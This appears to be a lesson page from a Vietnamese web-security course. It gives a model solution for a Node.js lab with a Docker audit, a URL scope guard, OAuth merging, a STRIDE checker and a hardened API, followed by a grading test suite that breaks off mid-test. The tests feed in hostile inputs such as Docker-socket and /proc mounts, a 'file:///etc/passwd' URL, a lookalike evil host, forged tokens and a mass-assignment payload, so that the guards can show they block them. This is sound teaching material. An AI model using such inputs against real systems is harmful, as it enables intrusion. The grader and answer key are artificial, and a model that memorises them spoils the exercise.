<p>Hãy tự hoàn thiện <code>chay/sec-0-3-lab/my-fix.mjs</code> trước khi đối chiếu bản mẫu này. Để ý hai chi tiết nhỏ nhưng rất hữu ích trong <code>02-loi-giai-clubpass.mjs</code>: thứ nhất, dòng <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> kiểm tra xem tệp đang được chạy trực tiếp (<code>node 02-loi-giai-clubpass.mjs</code>) hay được <code>import</code> từ tệp test — nhờ đó chạy trực tiếp thì in kết quả demo, còn khi <code>03-bo-test-cham-diem.mjs</code> nhập hàm vào thì không in rác ra màn hình; thứ hai, chuỗi <code>DEMO_SECRET</code> ở cuối tệp chỉ là giá trị giả để chạy demo ngoại tuyến (ở dự án thật luôn nạp từ biến môi trường máy chủ hoặc kho bí mật — học kỹ ở <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Chương 7</a>).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 02-loi-giai-clubpass.mjs và chạy: node 02-loi-giai-clubpass.mjs</span>
<span class="tok-comment">// Lời giải chuẩn cho Lab 0 (Chương 0 — Lab an toàn, Lỗi nền tảng &amp; Mô hình hoá mối đe doạ).</span>
import crypto from 'node:crypto';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PHẦN 1 (Bài 0.1): Bộ kiểm lab Docker tăng cứng &amp; chốt phạm vi URL chặt</span>
<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// Danh sách trắng cho Docker mount: chỉ cho named volume hoặc bind-mount nằm trong projectDir.</span>
<span class="tok-comment">// (Danh sách đen kiểu ['/etc', '/root', '/home', '/Users', 'docker.sock'] chỉ mang tính minh hoạ</span>
<span class="tok-comment">//  và sẽ để lọt /proc, /sys, /var, /opt hoặc đường dẫn tương đối '..'.)</span>
const NAMED_VOLUME_RE = /^[a-zA-Z0-9][a-zA-Z0-9_.-]*$/;
const LOOPBACK_HOSTS = new Set(['127.0.0.1', 'localhost', '[::1]']);

function isAllowedLabPort(portNumber) {
  return (
    portNumber === 3000 ||
    portNumber === 8080 ||
    (portNumber &gt;= 18500 &amp;&amp; portNumber &lt;= 18599)
  );
}

export function auditDockerLabSpecSafe(spec) {
  const findings = [];

  for (const portSpec of spec?.ports ?? []) {
    const parts = String(portSpec).split(':');
    const isLoopback = parts.length === 3 &amp;&amp; parts[0] === '127.0.0.1';
    if (!isLoopback) {
      findings.push({
        rule: 'LOOPBACK_ONLY',
        detail: &#96;Port "&#36;{portSpec}" must bind strictly to 127.0.0.1 (e.g. "127.0.0.1:&#36;{portSpec}")&#96;,
      });
    }
  }

  const allowedProjectRoot = path.resolve(spec?.projectDir ?? process.cwd());
  const rootPrefix = allowedProjectRoot.endsWith(path.sep)
    ? allowedProjectRoot
    : allowedProjectRoot + path.sep;
  const isFilesystemRoot = allowedProjectRoot === path.parse(allowedProjectRoot).root;

  for (const vol of spec?.volumes ?? []) {
    const raw = String(vol).trim();
    const colonIdx = raw.indexOf(':');
    if (colonIdx &lt;= 0) {
      findings.push({
        rule: 'NO_DANGEROUS_MOUNTS',
        detail: &#96;Mount "&#36;{vol}" must be a named volume or a bind-mount inside projectDir&#96;,
      });
      continue;
    }

    const source = raw.slice(0, colonIdx);
    <span class="tok-comment">// Named volume do Docker quản lý (vd "clubpass_data:/data") không phơi đường dẫn máy thật</span>
    if (NAMED_VOLUME_RE.test(source)) {
      continue;
    }

    const resolvedHost = path.resolve(allowedProjectRoot, source);
    const isInsideProject =
      !isFilesystemRoot &amp;&amp;
      (resolvedHost === allowedProjectRoot || resolvedHost.startsWith(rootPrefix));
    if (!isInsideProject) {
      findings.push({
        rule: 'NO_DANGEROUS_MOUNTS',
        detail: &#96;Mount "&#36;{vol}" escapes allowed projectDir (&#36;{allowedProjectRoot}); only in-project bind-mounts or named volumes are allowed&#96;,
      });
    }
  }

  if (spec?.privileged) {
    findings.push({ rule: 'NO_PRIVILEGED', detail: 'privileged mode disables container isolation' });
  }
  if (!Array.isArray(spec?.capDrop) || !spec.capDrop.includes('ALL')) {
    findings.push({ rule: 'DROP_CAPABILITIES', detail: 'capDrop must include "ALL"' });
  }
  if (!spec?.noNewPrivileges) {
    findings.push({ rule: 'NO_NEW_PRIVILEGES', detail: 'noNewPrivileges must be true' });
  }
  if (!spec?.memoryLimit || !spec?.pidsLimit) {
    findings.push({ rule: 'RESOURCE_LIMITS', detail: 'Both memoryLimit and pidsLimit are required' });
  }

  return { safe: findings.length === 0, findings };
}

export function assertSafeLabTargetSafe(urlString) {
  if (typeof urlString !== 'string' || urlString.trim() === '') {
    throw new Error('INVALID_URL');
  }
  let parsed;
  try {
    parsed = new URL(urlString);
  } catch {
    throw new Error('INVALID_URL');
  }

  if (parsed.protocol !== 'http:' &amp;&amp; parsed.protocol !== 'https:') {
    throw new Error('DISALLOWED_PROTOCOL');
  }
  if (!LOOPBACK_HOSTS.has(parsed.hostname)) {
    throw new Error('OUT_OF_SCOPE_HOST');
  }
  const portNumber = parsed.port
    ? Number(parsed.port)
    : parsed.protocol === 'https:'
      ? 443
      : 80;
  if (!Number.isInteger(portNumber) || !isAllowedLabPort(portNumber)) {
    throw new Error('DISALLOWED_LAB_PORT');
  }

  return {
    origin: parsed.origin,
    hostname: parsed.hostname,
    port: portNumber,
    pathname: parsed.pathname,
  };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PHẦN 2 (Bài 0.9): Danh sách trắng cấu hình, so thời gian hằng, gộp OAuth</span>
<span class="tok-comment">// =========================================================================</span>
export function buildPublicConfigSafe(env) {
  <span class="tok-comment">// Danh sách trắng rõ ràng: biến bí mật thêm về sau không bao giờ lọt ra trình duyệt</span>
  return {
    appName: String(env?.APP_NAME ?? 'ClubPass'),
    campusCode: String(env?.CAMPUS_CODE ?? ''),
    supportEmail: String(env?.SUPPORT_EMAIL ?? ''),
  };
}

export function verifyInternalWebhookSafe(received, expected) {
  if (typeof received !== 'string' || typeof expected !== 'string' || expected.length === 0) {
    return false;
  }
  const receivedBuf = Buffer.from(received, 'utf8');
  const expectedBuf = Buffer.from(expected, 'utf8');
  <span class="tok-comment">// Kiểm độ dài byte trước để timingSafeEqual không bao giờ ném RangeError</span>
  if (receivedBuf.length !== expectedBuf.length) {
    return false;
  }
  return crypto.timingSafeEqual(receivedBuf, expectedBuf);
}

function normalizeEmail(email) {
  return typeof email === 'string' ? email.trim().toLowerCase() : '';
}

export function mergeOAuthAccountSafe(existingUser, oauthProfile) {
  <span class="tok-comment">// Không bao giờ tự gộp nếu IdP chưa xác nhận quyền sở hữu email (vd email_verified === true của Google)</span>
  if (oauthProfile?.emailVerified !== true) {
    throw new Error('OAUTH_EMAIL_NOT_VERIFIED');
  }
  const existingEmail = normalizeEmail(existingUser?.email);
  const oauthEmail = normalizeEmail(oauthProfile?.email);
  if (!existingEmail || existingEmail !== oauthEmail) {
    throw new Error('OAUTH_EMAIL_MISMATCH');
  }

  const wasVerified = existingUser?.emailVerified === true;
  return {
    ...existingUser,
    oauthProvider: oauthProfile.provider,
    oauthSub: oauthProfile.sub,
    emailVerified: true,
    <span class="tok-comment">// Luật bảo mật (lỗi thật 15/11/2026): xoá mật khẩu cũ khi gộp tài khoản chưa xác thực</span>
    passwordHash: wasVerified ? existingUser.passwordHash : null,
  };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PHẦN 3 (Bài 0.2): Bộ kiểm tự động mô hình mối đe doạ STRIDE</span>
<span class="tok-comment">// =========================================================================</span>
const STRIDE_RULES = [
  { code: 'S', threat: 'Spoofing', required: 'signed_session', applies: () =&gt; true },
  { code: 'T', threat: 'Tampering', required: 'input_allowlist', applies: (r) =&gt; r.acceptsBody === true },
  { code: 'R', threat: 'Repudiation', required: 'audit_log', applies: (r) =&gt; r.sensitiveAction === true },
  { code: 'I', threat: 'Information Disclosure', required: 'owner_check', applies: (r) =&gt; r.returnsPrivateData === true },
  { code: 'D', threat: 'Denial of Service', required: 'rate_limit', applies: () =&gt; true },
  { code: 'E', threat: 'Elevation of Privilege', required: 'server_role_check', applies: (r) =&gt; r.adminOnly === true },
];

export function evaluateThreatModelSafe(model) {
  const findings = [];
  for (const routeEntry of model?.routes ?? []) {
    const controls = new Set(routeEntry.controls ?? []);
    for (const rule of STRIDE_RULES) {
      if (rule.applies(routeEntry) &amp;&amp; !controls.has(rule.required)) {
        findings.push({
          route: routeEntry.route,
          strideCode: rule.code,
          threat: rule.threat,
          missingControl: rule.required,
        });
      }
    }
  }
  return findings;
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PHẦN 4 (Bài 0.8 &amp; 0.2): Bộ xử lý HTTP ClubPass đã tăng cứng</span>
<span class="tok-comment">// =========================================================================</span>
const GATE_RE = /^[A-Z][0-9]{1,2}$/;

export function signClubPassToken(secret, userId, role) {
  const payload = &#96;&#36;{userId}.&#36;{role}&#96;;
  const sig = crypto.createHmac('sha256', secret).update(payload).digest('hex');
  return &#96;&#36;{payload}.&#36;{sig}&#96;;
}

function verifyClubPassToken(secret, authHeader) {
  if (typeof authHeader !== 'string' || !authHeader.startsWith('Bearer ')) {
    return null;
  }
  const token = authHeader.slice('Bearer '.length);
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  const [userId, role, providedSig] = parts;
  if (!userId || (role !== 'student' &amp;&amp; role !== 'staff') || !providedSig) {
    return null;
  }
  const expectedSig = crypto
    .createHmac('sha256', secret)
    .update(&#96;&#36;{userId}.&#36;{role}&#96;)
    .digest('hex');
  const a = Buffer.from(providedSig, 'utf8');
  const b = Buffer.from(expectedSig, 'utf8');
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return null;
  }
  return { userId, role };
}

export function createClubPassAppSafe({ secret, maxRequestsPerActor = 5 }) {
  const passes = new Map([
    ['P-101', { id: 'P-101', ownerId: 'sv-an', event: 'AI Hackathon', status: 'ISSUED', secretQr: 'QR-AN-8821' }],
    ['P-102', { id: 'P-102', ownerId: 'sv-binh', event: 'Cyber CTF', status: 'ISSUED', secretQr: 'QR-BINH-4409' }],
  ]);
  const auditLogs = [];
  const requestCounts = new Map();

  async function handleRequest(request) {
    <span class="tok-comment">// [S] Chống giả mạo: xác minh Bearer token ký HMAC (bỏ qua x-user-id / x-user-role)</span>
    const actor = verifyClubPassToken(secret, request.headers.get('authorization'));
    if (!actor) {
      return Response.json({ error: 'UNAUTHORIZED' }, { status: 401 });
    }

    <span class="tok-comment">// [D] Giới hạn tầng đã xác thực theo actor.userId (không bị lừa bởi x-client-ip;</span>
    <span class="tok-comment">//     ở môi trường thật cần thêm tầng giới hạn theo IP từ reverse proxy tin cậy trước bước xác thực)</span>
    const nextCount = (requestCounts.get(actor.userId) ?? 0) + 1;
    requestCounts.set(actor.userId, nextCount);
    if (nextCount &gt; maxRequestsPerActor) {
      return Response.json({ error: 'RATE_LIMIT_EXCEEDED' }, { status: 429 });
    }

    const url = new URL(request.url);
    const passMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)$/);
    if (request.method === 'GET' &amp;&amp; passMatch) {
      const pass = passes.get(passMatch[1]);
      if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
      <span class="tok-comment">// [I] Chống rò rỉ thông tin / IDOR: chỉ chủ vé hoặc staff được xem</span>
      if (pass.ownerId !== actor.userId &amp;&amp; actor.role !== 'staff') {
        return Response.json({ error: 'FORBIDDEN_NOT_OWNER' }, { status: 403 });
      }
      return Response.json({ pass }, { status: 200 });
    }

    const checkinMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)&#92;/checkin$/);
    if (request.method === 'POST' &amp;&amp; checkinMatch) {
      <span class="tok-comment">// [E] Chống leo thang đặc quyền: bắt buộc vai trò staff đã xác thực phía máy chủ</span>
      if (actor.role !== 'staff') {
        return Response.json({ error: 'FORBIDDEN_STAFF_ONLY' }, { status: 403 });
      }
      const pass = passes.get(checkinMatch[1]);
      if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });

      let body;
      try {
        body = await request.json();
      } catch {
        return Response.json({ error: 'INVALID_JSON' }, { status: 400 });
      }
      if (!body || typeof body !== 'object' || Array.isArray(body)) {
        return Response.json({ error: 'INVALID_BODY' }, { status: 400 });
      }

      <span class="tok-comment">// [T] Chống sửa dữ liệu / Mass Assignment: chỉ cho phép đúng trường { gate }</span>
      const keys = Object.keys(body);
      const unknownKeys = keys.filter((k) =&gt; k !== 'gate');
      if (unknownKeys.length &gt; 0) {
        return Response.json({ error: &#96;UNKNOWN_FIELDS:&#36;{unknownKeys.join(',')}&#96; }, { status: 400 });
      }
      if (typeof body.gate !== 'string' || !GATE_RE.test(body.gate)) {
        return Response.json({ error: 'INVALID_GATE_FORMAT' }, { status: 400 });
      }

      const updated = { ...pass, status: 'CHECKED_IN', gate: body.gate, checkedInBy: actor.userId };
      passes.set(pass.id, updated);

      <span class="tok-comment">// [R] Chống chối bỏ: ghi nhật ký kiểm toán có cấu trúc không cho sửa trực tiếp</span>
      auditLogs.push({
        actorId: actor.userId,
        action: 'CHECKIN_PASS',
        targetId: pass.id,
        gate: body.gate,
        at: new Date().toISOString(),
      });
      return Response.json({ pass: updated }, { status: 200 });
    }

    return Response.json({ error: 'ROUTE_NOT_FOUND' }, { status: 404 });
  }

  return {
    handleRequest,
    getAuditLogs: () =&gt; auditLogs.map((entry) =&gt; ({ ...entry })),
  };
}

<span class="tok-comment">// --- Tự chạy kiểm chứng khi gọi trực tiếp bằng node ---</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  console.log('=== [1] HARDENED DOCKER AUDIT &amp; URL SCOPE GUARD ===');
  const safeDocker = auditDockerLabSpecSafe({
    projectDir: '/workspace/clubpass-lab',
    ports: ['127.0.0.1:3000:3000'],
    volumes: ['./seed-data:/app/seed:ro', 'clubpass_data:/data'],
    privileged: false,
    capDrop: ['ALL'],
    noNewPrivileges: true,
    memoryLimit: '512m',
    pidsLimit: 256,
  });
  console.log('Hardened Docker spec safe?:', safeDocker.safe);
  try {
    assertSafeLabTargetSafe('http://127.0.0.1.evil.example/api');
  } catch (err) {
    console.log('Blocked spoofed host:', err.message);
  }
  console.log('Allowed local target:', assertSafeLabTargetSafe('http://127.0.0.1:18503/api/passes/P-101').origin);

  console.log('&#92;n=== [2] SAFE PUBLIC CONFIG, CONSTANT-TIME COMPARE &amp; OAUTH MERGE ===');
  const pubCfg = buildPublicConfigSafe({
    APP_NAME: 'ClubPass Campus',
    CAMPUS_CODE: 'FPTU-HCM',
    SUPPORT_EMAIL: 'clubpass@example.edu',
    PAYMENT_API_SECRET: 'sk_live_clubpass_99281a',
  });
  console.log('Safe public keys:', Object.keys(pubCfg).join(', '));
  console.log('Constant-time webhook verify (wrong len):', verifyInternalWebhookSafe('short', 'sync_tok_fptu_77412b'));
  const mergedUnverified = mergeOAuthAccountSafe(
    { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker_hash' },
    { provider: 'google', sub: 'g-9001', email: 'linh@fpt.edu.vn', emailVerified: true }
  );
  console.log('Unverified merge cleared attacker passwordHash?:', mergedUnverified.passwordHash === null);
  try {
    mergeOAuthAccountSafe(
      { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker_hash' },
      { provider: 'untrusted-idp', sub: 'u-9', email: 'linh@fpt.edu.vn', emailVerified: false }
    );
  } catch (err) {
    console.log('Blocked unverified IdP merge:', err.message);
  }

  console.log('&#92;n=== [3] AUTOMATED STRIDE THREAT MODEL AUDIT ===');
  const before = evaluateThreatModelSafe({
    routes: [
      { route: 'GET /api/passes/:id', acceptsBody: false, sensitiveAction: false, returnsPrivateData: true, adminOnly: false, controls: [] },
      { route: 'POST /api/passes/:id/checkin', acceptsBody: true, sensitiveAction: true, returnsPrivateData: false, adminOnly: true, controls: [] },
    ],
  });
  console.log('STRIDE findings BEFORE hardening:', before.length);

  console.log('&#92;n=== [4] HARDENED CLUBPASS API RUNTIME CHECK ===');
  const DEMO_SECRET = 'demo-only-local-lab0-secret-never-hardcode-in-prod';
  const app = createClubPassAppSafe({ secret: DEMO_SECRET, maxRequestsPerActor: 3 });
  const studentTok = signClubPassToken(DEMO_SECRET, 'sv-an', 'student');
  const staffTok = signClubPassToken(DEMO_SECRET, 'staff-hoa', 'staff');

  const rSpoof = await app.handleRequest(
    new Request('http://127.0.0.1:18503/api/passes/P-102', { headers: { 'x-user-id': 'sv-binh' } })
  );
  const rIdor = await app.handleRequest(
    new Request('http://127.0.0.1:18503/api/passes/P-102', { headers: { authorization: &#96;Bearer &#36;{studentTok}&#96; } })
  );
  const rCheckinOk = await app.handleRequest(
    new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{staffTok}&#96; },
      body: JSON.stringify({ gate: 'A1' }),
    })
  );
  console.log('Header spoofing status:', rSpoof.status, '| IDOR status:', rIdor.status, '| Staff checkin status:', rCheckinOk.status, '| Audit log entries:', app.getAuditLogs().length);
}</code></pre>

<div class="out">=== [1] HARDENED DOCKER AUDIT &amp; URL SCOPE GUARD ===
Hardened Docker spec safe?: true
Blocked spoofed host: OUT_OF_SCOPE_HOST
Allowed local target: http://127.0.0.1:18503

=== [2] SAFE PUBLIC CONFIG, CONSTANT-TIME COMPARE &amp; OAUTH MERGE ===
Safe public keys: appName, campusCode, supportEmail
Constant-time webhook verify (wrong len): false
Unverified merge cleared attacker passwordHash?: true
Blocked unverified IdP merge: OAUTH_EMAIL_NOT_VERIFIED

=== [3] AUTOMATED STRIDE THREAT MODEL AUDIT ===
STRIDE findings BEFORE hardening: 8

=== [4] HARDENED CLUBPASS API RUNTIME CHECK ===
Header spoofing status: 401 | IDOR status: 403 | Staff checkin status: 200 | Audit log entries: 1</div>

<div class="callout warn"><strong>Giới hạn của bản lab (đọc kỹ trước khi đem ra sản phẩm thật):</strong>
  <ul>
    <li><strong>Token HMAC tối giản:</strong> <code>signClubPassToken</code> / <code>verifyClubPassToken</code> <strong>không có hạn sử dụng (<code>exp</code>)</strong>, không theo định dạng chuẩn như JWT (JSON mã hoá base64url + bộ claim chuẩn) hay phiên mờ lưu phía máy chủ, và tách chuỗi theo dấu <code>'.'</code> — nên nếu <code>userId</code> có dấu chấm sẽ làm hỏng bước phân tích.</li>
    <li><strong>Bộ đếm rate limit không tự đặt lại:</strong> <code>requestCounts</code> chỉ là <code>Map</code> trong bộ nhớ <strong>không có cửa sổ thời gian trượt (sliding window) hay cố định</strong>, nên bộ đếm không bao giờ reset cho tới khi khởi động lại tiến trình.</li>
    <li><strong>Rate limit đặt sau bước xác thực:</strong> vì <code>createClubPassAppSafe</code> kiểm Bearer token xong mới đếm <code>requestCounts</code>, request không có token chỉ nhận <code>401</code> chứ không bị giới hạn — kẻ dò token hoặc flood ẩn danh chưa bị chặn bởi tầng này. Ở môi trường thật cần xếp thêm <strong>tầng giới hạn theo IP trước bước xác thực</strong> (chỉ tin IP từ reverse proxy / gateway tin cậy) phía trước tầng giới hạn theo <code>actor.userId</code>.</li>
    <li><strong>Lộ trình xử lý triệt để:</strong> <strong>Thử thách 1</strong> bên dưới bổ sung thu hồi phiên tức thì (<code>roleVersion</code>), còn <strong>Chương 4</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2 — Phiên &amp; cookie</a>, <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Bài 4.3 — Những cái bẫy của JWT</a> và <a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Bài 4.4 — Dò mật khẩu &amp; rate limit</a>) sẽ xử lý trọn vẹn <code>exp</code>, định dạng token/phiên chuẩn và rate limit theo cửa sổ nhiều tầng.</li>
  </ul>
</div>

<p>Giờ hãy chạy bộ chấm tự động 10 điểm (<code>chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</code>) bằng lệnh <code>node --test --test-reporter=spec chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</code>. Để chấm chính bài bạn tự viết, sửa dòng 15 từ <code>'./02-loi-giai-clubpass.mjs'</code> sang <code>'./my-fix.mjs'</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Chạy: node --test --test-reporter=spec chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Bộ chấm tự động 10 điểm cho Lab 0 (Chương 0 — Lab an toàn, Lỗi nền tảng &amp; STRIDE).</span>
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import {
  auditDockerLabSpecSafe,
  assertSafeLabTargetSafe,
  buildPublicConfigSafe,
  verifyInternalWebhookSafe,
  mergeOAuthAccountSafe,
  evaluateThreatModelSafe,
  createClubPassAppSafe,
  signClubPassToken,
} from './02-loi-giai-clubpass.mjs';

const TEST_SECRET = 'lab0-test-only-hmac-secret-2026';

describe('Lab 0 — Chapter 0 Security Foundations &amp; Threat Modelling (10/10 Rubric)', () =&gt; {
  it('1. Audits Docker lab specs: catches all 6 isolation mistakes (incl. mount allowlist) and passes hardened config', () =&gt; {
    const unsafe = auditDockerLabSpecSafe({
      projectDir: '/workspace/clubpass-lab',
      ports: ['3000:3000'],
      volumes: [
        '/var/run/docker.sock:/var/run/docker.sock',
        '/proc:/host-proc',
        '../outside-secrets:/secrets',
        '/workspace/clubpass-lab-evil:/evil',
      ],
      privileged: true,
      capDrop: [],
      noNewPrivileges: false,
      memoryLimit: null,
      pidsLimit: null,
    });
    assert.equal(unsafe.safe, false);
    const mountFindings = unsafe.findings.filter((f) =&gt; f.rule === 'NO_DANGEROUS_MOUNTS');
    assert.equal(mountFindings.length, 4);
    const rules = new Set(unsafe.findings.map((f) =&gt; f.rule));
    for (const expected of [
      'LOOPBACK_ONLY',
      'NO_DANGEROUS_MOUNTS',
      'NO_PRIVILEGED',
      'DROP_CAPABILITIES',
      'NO_NEW_PRIVILEGES',
      'RESOURCE_LIMITS',
    ]) {
      assert.ok(rules.has(expected), &#96;Missing rule &#36;{expected}&#96;);
    }

    const hardened = auditDockerLabSpecSafe({
      projectDir: '/workspace/clubpass-lab',
      ports: ['127.0.0.1:3000:3000'],
      volumes: ['./seed-data:/app/seed:ro', 'clubpass_data:/data'],
      privileged: false,
      capDrop: ['ALL'],
      noNewPrivileges: true,
      memoryLimit: '512m',
      pidsLimit: 256,
    });
    assert.equal(hardened.safe, true);
    assert.equal(hardened.findings.length, 0);
  });

  it('2. Scope guard parses with new URL(): blocks lookalike hosts, non-HTTP, and disallowed ports', () =&gt; {
    assert.throws(() =&gt; assertSafeLabTargetSafe('http://127.0.0.1.evil.example/api'), /OUT_OF_SCOPE_HOST/);
    assert.throws(() =&gt; assertSafeLabTargetSafe('https://example.com/login'), /OUT_OF_SCOPE_HOST/);
    assert.throws(() =&gt; assertSafeLabTargetSafe('file:///etc/passwd'), /DISALLOWED_PROTOCOL/);
    assert.throws(() =&gt; assertSafeLabTargetSafe('http://127.0.0.1:22/'), /DISALLOWED_LAB_PORT/);

    const ok1 = assertSafeLabTargetSafe('http://127.0.0.1:3000/rest/products/search');
    const ok2 = assertSafeLabTargetSafe('http://localhost:18503/api/passes');
    const ok3 = assertSafeLabTargetSafe('http://[::1]:8080/WebGoat');
    assert.equal(ok1.port, 3000);
    assert.equal(ok2.port, 18503);
    assert.equal(ok3.hostname, '[::1]');
  });

  it('3. Public config uses strict allowlist and never ships server secrets to the browser', () =&gt; {
    const pub = buildPublicConfigSafe({
      APP_NAME: 'ClubPass Campus',
      CAMPUS_CODE: 'FPTU-HCM',
      SUPPORT_EMAIL: 'clubpass@example.edu',
      PAYMENT_API_SECRET: 'sk_live_secret_123',
      INTERNAL_SYNC_TOKEN: 'sync_tok_999',
      NEW_FUTURE_SECRET: 'must_not_leak',
    });
    assert.deepEqual(Object.keys(pub).sort(), ['appName', 'campusCode', 'supportEmail']);
    assert.equal(pub.PAYMENT_API_SECRET, undefined);
    assert.equal(pub.NEW_FUTURE_SECRET, undefined);
  });

  it('4. Constant-time webhook verification handles wrong values, wrong lengths, and non-strings safely', () =&gt; {
    assert.equal(verifyInternalWebhookSafe('sync_tok_fptu_77412b', 'sync_tok_fptu_77412b'), true);
    assert.equal(verifyInternalWebhookSafe('sync_tok_fptu_77412x', 'sync_tok_fptu_77412b'), false);
    assert.equal(verifyInternalWebhookSafe('short', 'sync_tok_fptu_77412b'), false);
    assert.equal(verifyInternalWebhookSafe(null, 'sync_tok_fptu_77412b'), false);
    assert.equal(verifyInternalWebhookSafe({ $ne: '' }, 'sync_tok_fptu_77412b'), false);
  });

  it('5. OAuth merge requires verified matching IdP email and wipes untrusted password on unverified account', () =&gt; {
    const unverified = mergeOAuthAccountSafe(
      { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker' },
      { provider: 'google', sub: 'g-1', email: ' LINH@fpt.edu.vn ', emailVerified: true }
    );
    assert.equal(unverified.emailVerified, true);
    assert.equal(unverified.passwordHash, null);

    const verified = mergeOAuthAccountSafe(
      { email: 'nam@fpt.edu.vn', emailVerified: true, passwordHash: 'scrypt$legit_owner' },
      { provider: 'google', sub: 'g-2', email: 'nam@fpt.edu.vn', emailVerified: true }
    );
    assert.equal(verified.emailVerified, true);
    assert.equal(verified.passwordHash, 'scrypt$legit_owner');

    assert.throws(
      () =&gt;
        mergeOAuthAccountSafe(
          { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker' },
          { provider: 'untrusted-idp', sub: 'u-1', email: 'linh@fpt.edu.vn', emailVerified: false }
        ),
      /OAUTH_EMAIL_NOT_VERIFIED/
    );

    assert.throws(
      () =&gt;
        mergeOAuthAccountSafe(
          { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker' },
          { provider: 'google', sub: 'g-3', email: 'other@fpt.edu.vn', emailVerified: true }
        ),
      /OAUTH_EMAIL_MISMATCH/
    );
  });

  it('6. STRIDE threat model engine catches all 6 missing control categories on unhardened routes', () =&gt; {
    const findings = evaluateThreatModelSafe({
      routes: [
        { route: 'GET /api/passes/:id', acceptsBody: false, sensitiveAction: false, returnsPrivateData: true, adminOnly: false, controls: [] },
        { route: 'POST /api/passes/:id/checkin', acceptsBody: true, sensitiveAction: true, returnsPrivateData: false, adminOnly: true, controls: [] },
      ],
    });
    assert.equal(findings.length, 8);
    const codes = new Set(findings.map((f) =&gt; f.strideCode));
    assert.deepEqual([...codes].sort(), ['D', 'E', 'I', 'R', 'S', 'T']);
  });

  it('7. STRIDE threat model engine reports 0 findings once all baseline controls are present', () =&gt; {
    const findings = evaluateThreatModelSafe({
      routes: [
        {
          route: 'GET /api/passes/:id',
          acceptsBody: false,
          sensitiveAction: false,
          returnsPrivateData: true,
          adminOnly: false,
          controls: ['signed_session', 'owner_check', 'rate_limit'],
        },
        {
          route: 'POST /api/passes/:id/checkin',
          acceptsBody: true,
          sensitiveAction: true,
          returnsPrivateData: false,
          adminOnly: true,
          controls: ['signed_session', 'input_allowlist', 'audit_log', 'rate_limit', 'server_role_check'],
        },
      ],
    });
    assert.equal(findings.length, 0);
  });

  it('8. [S] &amp; [I] Blocks spoofed headers/forged tokens (401) and IDOR reads (403) while allowing owner', async () =&gt; {
    const app = createClubPassAppSafe({ secret: TEST_SECRET, maxRequestsPerActor: 10 });
    const anTok = signClubPassToken(TEST_SECRET, 'sv-an', 'student');

    const spoofHeader = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-102', {
        headers: { 'x-user-id': 'sv-binh', 'x-user-role': 'staff' },
      })
    );
    assert.equal(spoofHeader.status, 401);

    const forgedToken = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-102', {
        headers: { authorization: 'Bearer sv-binh.staff.deadbeef' },
      })
    );
    assert.equal(forgedToken.status, 401);

    const idorRead = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-102', {
        headers: { authorization: &#96;Bearer &#36;{anTok}&#96; },
      })
    );
    assert.equal(idorRead.status, 403);

    const ownRead = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101', {
        headers: { authorization: &#96;Bearer &#36;{anTok}&#96; },
      })
    );
    assert.equal(ownRead.status, 200);
    const body = await ownRead.json();
    assert.equal(body.pass.secretQr, 'QR-AN-8821');
  });

  it('9. [E], [T], [R] Blocks student checkin (403) &amp; extra fields (400), logs valid staff checkin', async () =&gt; {
    const app = createClubPassAppSafe({ secret: TEST_SECRET, maxRequestsPerActor: 10 });
    const anTok = signClubPassToken(TEST_SECRET, 'sv-an', 'student');
    const staffTok = signClubPassToken(TEST_SECRET, 'staff-hoa', 'staff');

    const studentCheckin = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{anTok}&#96; },
        body: JSON.stringify({ gate: 'A1' }),
      })
    );
    assert.equal(studentCheckin.status, 403);

    const massAssign = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{staffTok}&#96; },
        body: JSON.stringify({ gate: 'A1', role: 'superadmin' }),
      })
    );
    assert.equal(massAssign.status, 400);

    const validCheckin = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{staffTok}&#96; },
        body: JSON.stringify({ gate: 'A1' }),
      })
    );
